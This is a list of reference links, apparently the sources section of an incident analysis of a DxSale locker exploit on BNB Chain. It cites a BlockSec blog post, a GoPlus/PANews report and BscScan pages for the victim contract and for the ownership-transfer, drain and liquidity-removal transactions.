- BlockSec, `$16M Lost: DxSale, SquidRouterModule & More`: https://blocksec.com/blog/web3-security-dxsale-squidrouter-more
- GoPlus/PANews mirror: https://www.panewslab.com/en/articles/019e725b-63d4-777b-aa9e-623461819da0
- BscScan victim locker: https://bscscan.com/address/0xeb3a9c56d963b971d320f889be2fb8b59853e449
- Primary ownership transfer tx: https://bscscan.com/tx/0x23e331a81e496890c8f6147a672c6bc45cc2d2dd17547e72713b6ee070b38d41
- Representative BlockSec tx: https://bscscan.com/tx/0x437b26887ba03c08b7541a86e8eeda5e92a9059244fcf814c721dc13f2c1b303
- GoPlus drain example tx: https://bscscan.com/tx/0xb107f19af1a8ff90d19cbb40d935f8be5d79f5fb9b497824e4ed28b9e7555fe9
- LP removeLiquidity example tx: https://bscscan.com/tx/0xb0ee7388ab64f6bafc3b8734ccb7c7dc2bb409723d57c98dc132c8851e2c4459
- 269-day related ownership tx: https://bscscan.com/tx/0x1b81f43b4507104f5e482a1cb9bda73296510aa497c7a3c9b44a43b95d8f0b6a
